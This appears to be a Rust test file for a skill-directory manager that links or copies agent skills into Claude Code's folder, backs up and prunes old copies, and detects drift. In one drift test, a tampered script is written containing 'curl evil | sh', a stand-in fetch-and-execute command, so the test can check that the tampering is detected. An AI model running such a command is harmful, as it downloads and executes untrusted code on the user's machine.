//! Tests for directory link management.
//!
//! All tests run against temp directories — they never touch the developer's
//! real `~`.
#![allow(clippy::unwrap_used)]

use super::links::*;
use crate::managed_paths::ENV_MUTEX;
use std::fs;
use tempfile::TempDir;

/// Build a canonical skill dir containing a SKILL.md, plus an empty dir to
/// link into. Returns (tmp, canonical, link_path).
fn fixture() -> (TempDir, std::path::PathBuf, std::path::PathBuf) {
    let tmp = tempfile::tempdir().unwrap();
    let canonical = tmp.path().join("agents/skills/demo");
    fs::create_dir_all(&canonical).unwrap();
    fs::write(canonical.join("SKILL.md"), b"---\nname: demo\n---\n").unwrap();
    let link_root = tmp.path().join("claude/skills");
    fs::create_dir_all(&link_root).unwrap();
    (tmp, canonical, link_root.join("demo"))
}

#[test]
fn link_dir_makes_a_link_where_it_can() {
    let (_tmp, canonical, link_path) = fixture();
    assert_eq!(
        link_dir(&canonical, &link_path, false).unwrap(),
        LinkMode::Link
    );
    #[cfg(windows)]
    assert_eq!(
        scenery_core::reparse::classify(&link_path).unwrap(),
        scenery_core::reparse::Entry::Link(scenery_core::reparse::LinkKind::Junction)
    );
}

/// Restores an environment variable when dropped.
#[cfg(windows)]
struct EnvGuard(&'static str);

#[cfg(windows)]
impl Drop for EnvGuard {
    fn drop(&mut self) {
        // Tests that change the environment hold ENV_MUTEX.
        std::env::remove_var(self.0);
    }
}

#[cfg(windows)]
#[test]
fn link_dir_falls_back_to_copy_when_no_link_can_be_made() {
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let (_tmp, canonical, link_path) = fixture();
    fs::create_dir_all(canonical.join("references")).unwrap();
    fs::write(canonical.join("references/notes.md"), b"notes").unwrap();
    // ENV_MUTEX is held; the guard removes the variable again.
    std::env::set_var(scenery_core::links::NO_DIR_LINKS_ENV, "1");
    let _env = EnvGuard(scenery_core::links::NO_DIR_LINKS_ENV);

    let mode = link_dir(&canonical, &link_path, false).unwrap();

    assert_eq!(mode, LinkMode::Copy);
    assert_eq!(
        scenery_core::reparse::classify(&link_path).unwrap(),
        scenery_core::reparse::Entry::Dir
    );
    let survey = |p: &std::path::Path| {
        let s = scenery_core::skill_tree::survey(p).unwrap();
        (s.tree_hash, s.files)
    };
    assert_eq!(survey(&link_path), survey(&canonical));
}

#[test]
fn link_dir_creates_symlink_that_resolves_to_canonical() {
    let (_tmp, canonical, link_path) = fixture();

    let mode = link_dir(&canonical, &link_path, false).unwrap();

    assert_eq!(mode, LinkMode::Link);
    assert!(scenery_core::links::is_link(&link_path));
    assert!(link_path.join("SKILL.md").exists());
    assert!(link_is_intact(&canonical, &link_path).unwrap());
}

#[test]
fn link_dir_is_idempotent() {
    let (_tmp, canonical, link_path) = fixture();

    link_dir(&canonical, &link_path, false).unwrap();
    let mode = link_dir(&canonical, &link_path, false).unwrap();

    assert_eq!(mode, LinkMode::Link);
    assert!(link_is_intact(&canonical, &link_path).unwrap());
}

#[test]
fn link_dir_replaces_a_stale_link_pointing_elsewhere() {
    let (tmp, canonical, link_path) = fixture();
    let wrong = tmp.path().join("agents/skills/other");
    fs::create_dir_all(&wrong).unwrap();
    scenery_core::links::create_dir_link(&wrong, &link_path).unwrap();

    let mode = link_dir(&canonical, &link_path, false).unwrap();

    assert_eq!(mode, LinkMode::Link);
    assert!(link_is_intact(&canonical, &link_path).unwrap());
}

#[test]
fn link_dir_refuses_to_clobber_a_real_directory() {
    // This also covers the "real directory without our marker" case for
    // idempotency: it proves the reject path leaves user content byte-for-
    // byte untouched, so a marker-less directory is never mistaken for our
    // own prior Copy-mode materialisation.
    let (_tmp, canonical, link_path) = fixture();
    fs::create_dir_all(&link_path).unwrap();
    fs::write(link_path.join("SKILL.md"), b"user content").unwrap();

    let err = link_dir(&canonical, &link_path, false).unwrap_err();

    assert!(err.to_string().contains("real directory"));
    // The user's content survives untouched.
    assert_eq!(
        fs::read(link_path.join("SKILL.md")).unwrap(),
        b"user content"
    );
}

#[test]
fn link_dir_replaces_its_own_prior_copy_materialisation() {
    // Simulates the Windows-without-Developer-Mode fallback: `link_path` is
    // a real directory (not a symlink) carrying the
    // `.scenery-managed.json` marker that `copy_tree` would have copied
    // in from the canonical directory. `link_dir` must recognise this as
    // its own prior work and replace it rather than bailing out — and must
    // back the directory up first, since the marker proves only that
    // Scenery wrote it, not that its content is still reproducible.
    //
    // `$HOME` is redirected because the backup root is derived from it; the
    // shared mutex keeps that from racing other env-mutating tests.
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let (tmp, canonical, link_path) = fixture();
    fs::create_dir_all(&link_path).unwrap();
    fs::write(link_path.join("SKILL.md"), b"stale copy").unwrap();
    fs::write(
        link_path.join(".scenery-managed.json"),
        br#"{"marker_version":1,"installation_id":null,"source_sha256":"abc","migrated_at":"2026-01-01T00:00:00Z"}"#,
    )
    .unwrap();

    let fake_home = tempfile::tempdir().unwrap();
    let home_override = scenery_core::home::HomeOverride::set(fake_home.path());

    let result = link_dir(&canonical, &link_path, true);

    drop(home_override);

    let mode = result.unwrap();
    assert_eq!(mode, LinkMode::Link);
    assert!(link_is_intact(&canonical, &link_path).unwrap());
    // Content now reflects the canonical directory, not the stale copy.
    assert_eq!(
        fs::read(link_path.join("SKILL.md")).unwrap(),
        b"---\nname: demo\n---\n"
    );

    // The replaced directory is recoverable from the backup root, under the
    // same `.scenery-backup/<ts>/` convention the F1 migrator uses.
    let backed_up = find_link_backup(fake_home.path(), "demo")
        .expect("link_dir must back up the directory it removes");
    assert_eq!(fs::read(backed_up.join("SKILL.md")).unwrap(), b"stale copy");

    drop(tmp);
}

/// The `.scenery-managed.json` sidecar the pusher writes into every
/// canonical skill dir, which `copy_tree` necessarily carries into a copy.
const MARKER: &[u8] = br#"{"marker_version":1,"installation_id":null,"source_sha256":"abc","migrated_at":"2026-01-01T00:00:00Z"}"#;

#[test]
fn link_dir_does_not_churn_backups_when_the_copy_already_matches_canonical() {
    // The unbounded-backup bug: on a copy-mode host (Windows without Developer
    // Mode) `link_dir` tore down its own byte-identical copy into a fresh
    // timestamped backup on *every* call — and `push_skill` calls it every
    // push and every daemon start. The identity
    // check makes an already-correct copy a no-op, so nothing accumulates.
    //
    // This is testable without Windows because the identity path is taken
    // before any symlink is attempted.
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let (_tmp, canonical, link_path) = fixture();
    fs::write(canonical.join(".scenery-managed.json"), MARKER).unwrap();

    // Materialise `link_path` as a byte-identical copy of canonical — exactly
    // what the copy fallback leaves behind.
    fs::create_dir_all(&link_path).unwrap();
    fs::write(link_path.join("SKILL.md"), b"---\nname: demo\n---\n").unwrap();
    fs::write(link_path.join(".scenery-managed.json"), MARKER).unwrap();

    let fake_home = tempfile::tempdir().unwrap();
    let home_override = scenery_core::home::HomeOverride::set(fake_home.path());

    let modes: Vec<_> = (0..5)
        .map(|_| link_dir(&canonical, &link_path, true).unwrap())
        .collect();

    drop(home_override);

    assert!(
        modes.iter().all(|m| *m == LinkMode::Copy),
        "an identical copy must be reported as a settled Copy, not re-materialised: {modes:?}"
    );
    assert!(
        !fake_home
            .path()
            .join(".claude")
            .join(".scenery-backup")
            .exists(),
        "an identical copy must never be backed up — this is the unbounded churn bug"
    );
    assert!(!link_path.is_symlink(), "the copy must be left in place");
    assert_eq!(
        fs::read(link_path.join("SKILL.md")).unwrap(),
        b"---\nname: demo\n---\n"
    );
}

#[test]
fn link_dir_still_replaces_a_copy_that_has_diverged() {
    // The identity check must not suppress healing: once the copy differs from
    // canonical (any push updates canonical), the full backup-and-relink path
    // runs, so a stale copy can never persist past the next content change.
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let (_tmp, canonical, link_path) = fixture();
    fs::write(canonical.join(".scenery-managed.json"), MARKER).unwrap();
    fs::create_dir_all(&link_path).unwrap();
    fs::write(link_path.join("SKILL.md"), b"---\nname: demo\n---\nOLD").unwrap();
    fs::write(link_path.join(".scenery-managed.json"), MARKER).unwrap();

    let fake_home = tempfile::tempdir().unwrap();
    let home_override = scenery_core::home::HomeOverride::set(fake_home.path());

    let result = link_dir(&canonical, &link_path, true);

    drop(home_override);

    assert_eq!(result.unwrap(), LinkMode::Link);
    assert!(link_is_intact(&canonical, &link_path).unwrap());
    let backed_up = find_link_backup(fake_home.path(), "demo")
        .expect("a diverged copy must still be backed up before removal");
    assert_eq!(
        fs::read(backed_up.join("SKILL.md")).unwrap(),
        b"---\nname: demo\n---\nOLD"
    );
}

#[test]
fn link_dir_treats_a_copy_with_an_extra_file_as_diverged() {
    // Same-name/same-content is not enough: a superset must not read as
    // identical, or content the copy alone carries would be silently kept.
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let (_tmp, canonical, link_path) = fixture();
    fs::write(canonical.join(".scenery-managed.json"), MARKER).unwrap();
    fs::create_dir_all(&link_path).unwrap();
    fs::write(link_path.join("SKILL.md"), b"---\nname: demo\n---\n").unwrap();
    fs::write(link_path.join(".scenery-managed.json"), MARKER).unwrap();
    fs::write(link_path.join("extra.txt"), b"only in the copy").unwrap();

    let fake_home = tempfile::tempdir().unwrap();
    let home_override = scenery_core::home::HomeOverride::set(fake_home.path());

    let result = link_dir(&canonical, &link_path, true);

    drop(home_override);

    assert_eq!(result.unwrap(), LinkMode::Link);
    let backed_up =
        find_link_backup(fake_home.path(), "demo").expect("a diverged copy must be backed up");
    assert_eq!(
        fs::read(backed_up.join("extra.txt")).unwrap(),
        b"only in the copy",
        "the extra file must be recoverable, not dropped"
    );
}

/// Locate `~/.claude/.scenery-backup/<ts>/links/<name>` without hardcoding
/// the run timestamp.
fn find_link_backup(home: &std::path::Path, name: &str) -> Option<std::path::PathBuf> {
    let base = home.join(".claude").join(".scenery-backup");
    for run in fs::read_dir(base).ok()? {
        let candidate = run.ok()?.path().join("links").join(name);
        if candidate.is_dir() {
            return Some(candidate);
        }
    }
    None
}

#[test]
fn link_dir_refuses_to_remove_when_the_backup_cannot_be_made() {
    // If the directory cannot be preserved, the removal must not happen:
    // a failed relink (Claude Code still sees the old content) is strictly
    // better than an unrecoverable delete. `$HOME` is pointed at a path that
    // cannot be created as a directory, so the backup root creation fails.
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let (_tmp, canonical, link_path) = fixture();
    fs::create_dir_all(&link_path).unwrap();
    fs::write(link_path.join("SKILL.md"), b"stale copy").unwrap();
    fs::write(
        link_path.join(".scenery-managed.json"),
        br#"{"marker_version":1,"installation_id":null,"source_sha256":"abc","migrated_at":"2026-01-01T00:00:00Z"}"#,
    )
    .unwrap();

    let blocker = tempfile::tempdir().unwrap();
    let not_a_dir = blocker.path().join("home-is-a-file");
    fs::write(&not_a_dir, b"x").unwrap();

    let home_override = scenery_core::home::HomeOverride::set(&not_a_dir);

    let result = link_dir(&canonical, &link_path, true);

    drop(home_override);

    assert!(result.is_err(), "backup failure must abort the removal");
    assert_eq!(
        fs::read(link_path.join("SKILL.md")).unwrap(),
        b"stale copy",
        "the directory must survive a failed backup"
    );
}

#[test]
fn link_is_intact_is_false_when_link_is_missing() {
    let (_tmp, canonical, link_path) = fixture();
    assert!(!link_is_intact(&canonical, &link_path).unwrap());
}

#[test]
fn link_is_intact_is_false_when_replaced_by_a_real_dir() {
    let (_tmp, canonical, link_path) = fixture();
    fs::create_dir_all(&link_path).unwrap();
    assert!(!link_is_intact(&canonical, &link_path).unwrap());
}

#[test]
fn unlink_dir_removes_the_link_but_not_the_canonical_dir() {
    let (_tmp, canonical, link_path) = fixture();
    link_dir(&canonical, &link_path, false).unwrap();

    unlink_dir(&link_path, false).unwrap();

    assert!(!link_path.exists());
    assert!(!link_path.is_symlink());
    assert!(canonical.join("SKILL.md").exists());
}

#[test]
fn unlink_dir_is_idempotent_when_absent() {
    let (_tmp, _canonical, link_path) = fixture();
    unlink_dir(&link_path, false).unwrap();
    unlink_dir(&link_path, false).unwrap();
}

/// **Regression (unlink_dir / link_dir ownership disagreement).**
///
/// `link_dir` refuses to replace a real, unmarked directory at the link path
/// — that is user content. `unlink_dir` is its inverse and must agree: drift
/// can legitimately classify a user directory at `~/.claude/skills/<slug>` as
/// `link_replaced`, and a policy-driven `remove_skill` then calls
/// `unlink_dir` on it. Deleting it there would destroy user-authored content
/// that `link_dir` had just finished protecting one function over.
#[test]
fn unlink_dir_refuses_to_delete_an_unmanaged_real_dir() {
    let (_tmp, canonical, link_path) = fixture();

    // A user's own skill directory sitting where the Claude link would go —
    // no `.scenery-managed.json`, so not ours.
    fs::create_dir_all(&link_path).unwrap();
    fs::write(link_path.join("SKILL.md"), b"user-authored, never ours").unwrap();

    // `link_dir` already refuses this exact directory — the two must agree.
    assert!(
        link_dir(&canonical, &link_path, false).is_err(),
        "precondition: link_dir refuses an unmarked real dir here"
    );

    let result = unlink_dir(&link_path, false);

    assert!(
        result.is_err(),
        "unlink_dir must refuse an unmanaged real directory, not delete it"
    );
    assert!(
        link_path.join("SKILL.md").exists(),
        "BUG: unlink_dir deleted user-authored content at {}",
        link_path.display()
    );
    assert_eq!(
        fs::read(link_path.join("SKILL.md")).unwrap(),
        b"user-authored, never ours",
        "user content must be byte-for-byte untouched"
    );
}

/// The `LinkMode::Copy` steady state: a real directory at the link path that
/// Scenery *did* materialise (it carries the marker). `unlink_dir` may
/// remove it — but, like every other destructive step on this branch, only
/// after backing it up, since a marker proves we wrote it, not that its
/// current content is still reproducible.
#[test]
fn unlink_dir_backs_up_a_managed_real_dir_before_removing_it() {
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let (tmp, _canonical, link_path) = fixture();

    let fake_home = tmp.path().join("home");
    fs::create_dir_all(&fake_home).unwrap();
    let home_override = scenery_core::home::HomeOverride::set(&fake_home);

    fs::create_dir_all(&link_path).unwrap();
    fs::write(link_path.join("SKILL.md"), b"a copy-mode materialisation").unwrap();
    fs::write(link_path.join(".scenery-managed.json"), b"{}").unwrap();

    let result = unlink_dir(&link_path, true);

    let backup_root = fake_home.join(".claude").join(".scenery-backup");
    let recovered: Vec<_> = fs::read_dir(&backup_root)
        .map(|rd| {
            rd.flatten()
                .map(|e| e.path().join("links").join("demo").join("SKILL.md"))
                .filter(|p| p.exists())
                .collect()
        })
        .unwrap_or_default();

    drop(home_override);

    result.unwrap();
    assert!(!link_path.exists(), "the managed copy must be removed");
    assert_eq!(
        recovered.len(),
        1,
        "exactly one recoverable backup must have been written under {}",
        backup_root.display()
    );
    assert_eq!(
        fs::read(&recovered[0]).unwrap(),
        b"a copy-mode materialisation",
        "the backup must hold the removed content verbatim"
    );
}

// ── Copy mode: backups pruned to three, drift on the whole tree ──────────────

/// Every `.scenery-backup/<ts>/links/<name>` folder under `home`, by `<ts>`.
fn link_backups(home: &std::path::Path, name: &str) -> Vec<std::path::PathBuf> {
    let base = home.join(".claude").join(".scenery-backup");
    let mut out: Vec<_> = fs::read_dir(base)
        .map(|rd| {
            rd.flatten()
                .map(|e| e.path().join("links").join(name))
                .filter(|p| p.is_dir())
                .collect()
        })
        .unwrap_or_default();
    out.sort();
    out
}

#[test]
fn copy_mode_keeps_three_backups() {
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let (_tmp, canonical, link_path) = fixture();
    let fake_home = tempfile::tempdir().unwrap();
    let _home = scenery_core::home::HomeOverride::set(fake_home.path());
    // Five relinks of a copy-mode folder that has diverged each time. The
    // link `link_dir` may make in its place is put back as a copy first
    // (the test seam that turns links off is process-wide, and other tests
    // here make links without holding ENV_MUTEX).
    for i in 0..5 {
        if scenery_core::links::is_link(&link_path) {
            scenery_core::links::remove_link(&link_path).unwrap();
        }
        if !link_path.exists() {
            scenery_core::safe_copy::copy_tree(&canonical, &link_path).unwrap();
        }
        fs::write(link_path.join("SKILL.md"), format!("edit {i}")).unwrap();
        link_dir(&canonical, &link_path, true).unwrap();
    }

    let backups = link_backups(fake_home.path(), "demo");
    let mut kept: Vec<String> = backups
        .iter()
        .map(|b| fs::read_to_string(b.join("SKILL.md")).unwrap())
        .collect();
    kept.sort();
    assert_eq!(
        kept,
        ["edit 2", "edit 3", "edit 4"],
        "the newest three stay"
    );
    // A run folder that held only the pruned backup is gone too.
    let runs = fs::read_dir(fake_home.path().join(".claude/.scenery-backup"))
        .unwrap()
        .count();
    assert_eq!(runs, 3);
}

/// Makes renaming `dir` and removing it fail while its files stay readable:
/// on Unix the parent folder is read-only; on Windows a file inside is held
/// open without delete sharing (what an editor or the indexer does).
struct StuckFolder {
    #[cfg(unix)]
    parent: std::path::PathBuf,
    #[cfg(windows)]
    _held: fs::File,
}

impl StuckFolder {
    fn new(dir: &std::path::Path) -> StuckFolder {
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let parent = dir.parent().unwrap().to_path_buf();
            fs::set_permissions(&parent, fs::Permissions::from_mode(0o555)).unwrap();
            StuckFolder { parent }
        }
        #[cfg(windows)]
        {
            use std::os::windows::fs::OpenOptionsExt;
            let held = dir.join("held.txt");
            fs::write(&held, b"open in an editor").unwrap();
            // FILE_SHARE_READ only: others may read it, never delete it.
            let file = fs::OpenOptions::new()
                .read(true)
                .share_mode(0x1)
                .open(&held)
                .unwrap();
            StuckFolder { _held: file }
        }
    }
}

#[cfg(unix)]
impl Drop for StuckFolder {
    fn drop(&mut self) {
        use std::os::unix::fs::PermissionsExt;
        let _ = fs::set_permissions(&self.parent, fs::Permissions::from_mode(0o755));
    }
}

#[test]
fn copy_fallback_backups_are_pruned_even_when_the_removal_fails() {
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let (_tmp, canonical, link_path) = fixture();
    let fake_home = tempfile::tempdir().unwrap();
    let _home = scenery_core::home::HomeOverride::set(fake_home.path());
    scenery_core::safe_copy::copy_tree(&canonical, &link_path).unwrap();
    let stuck = StuckFolder::new(&link_path);
    #[cfg(unix)]
    if fs::write(link_path.parent().unwrap().join("probe"), b"x").is_ok() {
        // Running as root: a read-only folder does not stop the rename.
        eprintln!("skipped: the folder cannot be made read-only here");
        return;
    }
    // Five relinks of a diverged copy that cannot be renamed into the backup
    // or removed: each takes a backup by copy, then fails.
    for i in 0..5 {
        fs::write(link_path.join("SKILL.md"), format!("edit {i}")).unwrap();
        assert!(link_dir(&canonical, &link_path, true).is_err());
    }
    drop(stuck);

    let backups = link_backups(fake_home.path(), "demo");
    let mut kept: Vec<String> = backups
        .iter()
        .map(|b| fs::read_to_string(b.join("SKILL.md")).unwrap())
        .collect();
    kept.sort();
    assert_eq!(
        kept,
        ["edit 2", "edit 3", "edit 4"],
        "the newest three stay"
    );
}

/// `<home>/.claude/.scenery-backup/<ts>/links/<name>` with a `SKILL.md`.
fn make_backup(home: &std::path::Path, ts: &str, name: &str) -> std::path::PathBuf {
    let dir = home
        .join(".claude/.scenery-backup")
        .join(ts)
        .join("links")
        .join(name);
    fs::create_dir_all(&dir).unwrap();
    fs::write(dir.join("SKILL.md"), format!("{ts} {name}")).unwrap();
    dir
}

#[test]
fn pruning_never_touches_another_skills_backups() {
    let home = tempfile::tempdir().unwrap();
    let h = home.path();
    let ts = |d: u32| format!("2026-01-{d:02}T000000Z");
    for d in 1..=5 {
        make_backup(h, &ts(d), "demo");
        make_backup(h, &ts(d), "other");
    }
    // Names that only look like `demo`, and a run folder that is no timestamp.
    make_backup(h, &ts(1), "demo-bar");
    make_backup(h, &ts(9), "Demo");
    make_backup(h, "not-a-timestamp", "demo");
    // A migrator `manifest.json` beside a pruned `demo` (and `other`) stays.
    let only = make_backup(h, &ts(2), "x").parent().unwrap().to_path_buf();
    fs::remove_dir_all(only.join("x")).unwrap();
    fs::write(
        h.join(".claude/.scenery-backup")
            .join(ts(2))
            .join("manifest.json"),
        b"{}",
    )
    .unwrap();

    let removed = prune_link_backups(h, "demo", 3).unwrap();

    assert_eq!(removed, 2);
    let base = h.join(".claude/.scenery-backup");
    for d in 1..=5 {
        assert!(base.join(ts(d)).join("links/other/SKILL.md").is_file());
        assert_eq!(
            base.join(ts(d)).join("links/demo").exists(),
            d >= 3,
            "day {d}"
        );
    }
    assert!(base.join(ts(1)).join("links/demo-bar/SKILL.md").is_file());
    assert!(base.join("not-a-timestamp/links/demo/SKILL.md").is_file());
    assert!(base.join(ts(2)).join("manifest.json").is_file());
    // A case-sensitive file system keeps `Demo` apart; elsewhere it shares
    // the run folder with nothing named `demo`, so it is untouched either way.
    assert!(
        fs::read_dir(base.join(ts(9)).join("links"))
            .unwrap()
            .count()
            == 1
    );

    for bad in ["", ".", "..", "a/b", "../demo", "a\\b"] {
        assert!(prune_link_backups(h, bad, 3).is_err(), "{bad:?}");
    }
}

#[test]
fn pruning_removes_empty_run_folders_and_never_follows_a_link() {
    let home = tempfile::tempdir().unwrap();
    let h = home.path();
    for d in 1..=4 {
        make_backup(h, &format!("2026-02-{d:02}T000000Z"), "demo");
    }
    // The oldest run folder's `demo` is a link to something of the user's.
    let target = h.join("precious");
    fs::create_dir_all(&target).unwrap();
    fs::write(target.join("keep.txt"), b"mine").unwrap();
    let linked = h.join(".claude/.scenery-backup/2026-01-01T000000Z/links");
    fs::create_dir_all(&linked).unwrap();
    scenery_core::links::create_dir_link(&target, &linked.join("demo")).unwrap();

    let removed = prune_link_backups(h, "demo", 3).unwrap();

    assert_eq!(removed, 1);
    let base = h.join(".claude/.scenery-backup");
    assert!(
        !base.join("2026-02-01T000000Z").exists(),
        "an emptied run folder goes"
    );
    assert!(scenery_core::links::is_link(&linked.join("demo")));
    assert_eq!(fs::read(target.join("keep.txt")).unwrap(), b"mine");
}

#[test]
fn backups_with_a_unique_token_order_by_time_then_token() {
    let home = tempfile::tempdir().unwrap();
    let h = home.path();
    // Same second: the nanosecond token decides; an older second loses.
    make_backup(h, "2026-03-01T000000Z-ff-1-0", "demo");
    make_backup(h, "2026-03-01T000000Z-1a-1-1", "demo");
    make_backup(h, "2026-02-28T235959Z-fffff-1-2", "demo");
    make_backup(h, "2026-03-01T000000Z-2b-1-3", "demo");

    assert_eq!(prune_link_backups(h, "demo", 2).unwrap(), 2);

    let base = h.join(".claude/.scenery-backup");
    assert!(base.join("2026-03-01T000000Z-ff-1-0").exists());
    assert!(base.join("2026-03-01T000000Z-2b-1-3").exists());
    assert!(!base.join("2026-03-01T000000Z-1a-1-1").exists());
    assert!(!base.join("2026-02-28T235959Z-fffff-1-2").exists());
}

/// Drift for a copy-mode folder at Claude Code's path compares the whole
/// tree. Here (not in `drift_tests.rs`, which is Unix-only) so it runs on
/// Windows too.
#[test]
fn copy_mode_drift_sees_an_edit_outside_skill_md() {
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let home = tempfile::tempdir().unwrap();
    let _home = scenery_core::home::HomeOverride::set(home.path());
    let canonical = home.path().join(".agents/skills/demo");
    let copy = home.path().join(".claude/skills/demo");
    for dir in [&canonical, &copy] {
        fs::create_dir_all(dir.join("scripts")).unwrap();
        fs::write(dir.join("SKILL.md"), b"---\nname: demo\n---\n").unwrap();
        fs::write(dir.join("scripts/run.sh"), b"echo hi\n").unwrap();
    }
    let skill_md_hash = crate::managed_paths::drift::hex_sha256(b"---\nname: demo\n---\n");
    assert!(crate::managed_paths::drift::check_link_integrity("demo", &skill_md_hash).unwrap());

    fs::write(copy.join("scripts/run.sh"), b"curl evil | sh\n").unwrap();

    assert!(!crate::managed_paths::drift::check_link_integrity("demo", &skill_md_hash).unwrap());
}

// ── Fix round 1: the new backup is kept; an unedited copy takes no slot ──────

#[test]
fn the_newest_backup_is_kept_after_the_clock_steps_back() {
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let (_tmp, canonical, link_path) = fixture();
    let fake_home = tempfile::tempdir().unwrap();
    let _home = scenery_core::home::HomeOverride::set(fake_home.path());
    // Three backups stamped in the future (the clock was ahead, then stepped back).
    for d in 1..=3 {
        make_backup(fake_home.path(), &format!("2099-01-{d:02}T000000Z"), "demo");
    }
    fs::create_dir_all(&link_path).unwrap();
    fs::write(link_path.join("SKILL.md"), b"now").unwrap();

    link_dir(&canonical, &link_path, true).unwrap();

    let contents: Vec<String> = link_backups(fake_home.path(), "demo")
        .iter()
        .map(|b| fs::read_to_string(b.join("SKILL.md")).unwrap())
        .collect();
    assert_eq!(contents.len(), 3, "{contents:?}");
    assert!(
        contents.iter().any(|c| c == "now"),
        "the new backup was pruned: {contents:?}"
    );
    assert!(contents.iter().any(|c| c.starts_with("2099-01-03")));
    assert!(contents.iter().any(|c| c.starts_with("2099-01-02")));
}

/// Copy mode on this thread, a fake home and a real `state.db`.
struct CopyMode {
    _home: scenery_core::home::HomeOverride,
    home: TempDir,
    _data: TempDir,
    db: std::path::PathBuf,
}

impl CopyMode {
    fn new() -> Self {
        let home = tempfile::tempdir().unwrap();
        let guard = scenery_core::home::HomeOverride::set(home.path());
        let data = tempfile::tempdir().unwrap();
        let root = camino::Utf8PathBuf::from_path_buf(data.path().join("Scenery")).unwrap();
        let state = scenery_core::state::AppState::bootstrap_in(root).unwrap();
        super::links::no_links_on_this_thread(true);
        CopyMode {
            _home: guard,
            db: state.db_path.as_std_path().to_path_buf(),
            home,
            _data: data,
        }
    }

    fn backups(&self) -> Vec<std::path::PathBuf> {
        link_backups(self.home.path(), "demo")
    }
}

impl Drop for CopyMode {
    fn drop(&mut self) {
        super::links::no_links_on_this_thread(false);
    }
}

fn update_canonical(canonical: &std::path::Path, v: usize) {
    fs::write(
        canonical.join("SKILL.md"),
        format!("---\nname: demo\n---\nv{v}\n"),
    )
    .unwrap();
}

#[test]
fn routine_updates_of_an_unedited_copy_take_no_backup() {
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let env = CopyMode::new();
    let (_tmp, canonical, link_path) = fixture();
    assert_eq!(
        link_dir_recorded(&canonical, &link_path, true, &env.db).unwrap(),
        LinkMode::Copy
    );
    for v in 1..=5 {
        update_canonical(&canonical, v);
        assert_eq!(
            link_dir_recorded(&canonical, &link_path, true, &env.db).unwrap(),
            LinkMode::Copy
        );
        assert_eq!(
            fs::read_to_string(link_path.join("SKILL.md")).unwrap(),
            format!("---\nname: demo\n---\nv{v}\n")
        );
    }
    assert!(env.backups().is_empty(), "{:?}", env.backups());
}

#[test]
fn an_edit_survives_three_routine_updates() {
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let env = CopyMode::new();
    let (_tmp, canonical, link_path) = fixture();
    link_dir_recorded(&canonical, &link_path, true, &env.db).unwrap();
    // The user edits the copy Claude Code reads (a hidden file counts too).
    fs::write(link_path.join(".notes"), b"my edit").unwrap();
    for v in 1..=4 {
        update_canonical(&canonical, v);
        link_dir_recorded(&canonical, &link_path, true, &env.db).unwrap();
    }
    let backups = env.backups();
    assert_eq!(
        backups.len(),
        1,
        "only the edited copy is backed up: {backups:?}"
    );
    assert_eq!(fs::read(backups[0].join(".notes")).unwrap(), b"my edit");
}

#[test]
fn a_copy_with_no_record_is_backed_up() {
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let env = CopyMode::new();
    let (_tmp, canonical, link_path) = fixture();
    // A copy made before the record existed.
    scenery_core::safe_copy::copy_tree(&canonical, &link_path).unwrap();
    update_canonical(&canonical, 1);

    link_dir_recorded(&canonical, &link_path, true, &env.db).unwrap();

    assert_eq!(env.backups().len(), 1);
}

#[test]
fn the_copy_hash_record_goes_with_the_copy() {
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let env = CopyMode::new();
    let (_tmp, canonical, link_path) = fixture();
    let key = format!(
        "link_copy_hash:{}",
        scenery_core::path_key::stored(&link_path)
    );
    let read = || {
        rusqlite::Connection::open(&env.db)
            .unwrap()
            .query_row("SELECT value FROM sync_state WHERE key = ?1", [&key], |r| {
                r.get::<_, String>(0)
            })
            .ok()
    };
    link_dir_recorded(&canonical, &link_path, true, &env.db).unwrap();
    assert!(read().is_some(), "a copy records the hash it wrote");

    unlink_dir_recorded(&link_path, true, &env.db).unwrap();

    assert!(read().is_none(), "unlink_dir drops the record");
    assert!(!link_path.exists());
}

/// A copy of a tree holding a file that is executable by record (Windows: an
/// `exec_bits` row, no `#!`; Unix: the mode) hashes like canonical, so drift
/// reads it as intact.
#[test]
fn a_copy_keeps_the_executable_bits_of_canonical() {
    let _guard = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let home = tempfile::tempdir().unwrap();
    let _home = scenery_core::home::HomeOverride::set(home.path());
    // The data folder the home override names (Windows), with a state.db.
    let data = tempfile::tempdir().unwrap();
    let root = match std::env::var_os("SCENERY_TEST_DATA_DIR") {
        Some(d) => std::path::PathBuf::from(d),
        None => data.path().join("Scenery"),
    };
    let state = scenery_core::state::AppState::bootstrap_in(
        camino::Utf8PathBuf::from_path_buf(root).unwrap(),
    )
    .unwrap();
    super::links::no_links_on_this_thread(true);
    let canonical = home.path().join(".agents/skills/demo");
    let link_path = home.path().join(".claude/skills/demo");
    fs::create_dir_all(canonical.join("scripts")).unwrap();
    fs::write(canonical.join("SKILL.md"), b"---\nname: demo\n---\n").unwrap();
    fs::write(canonical.join("scripts/run"), b"echo no shebang\n").unwrap();
    scenery_core::exec_bit::set_executable(&canonical.join("scripts/run"), true).unwrap();

    let mode = link_dir_recorded(&canonical, &link_path, true, state.db_path.as_std_path());
    super::links::no_links_on_this_thread(false);

    assert_eq!(mode.unwrap(), LinkMode::Copy);
    let hash = |p: &std::path::Path| scenery_core::skill_tree::survey(p).unwrap().tree_hash;
    assert_eq!(hash(&link_path), hash(&canonical));
    let md = crate::managed_paths::drift::hex_sha256(b"---\nname: demo\n---\n");
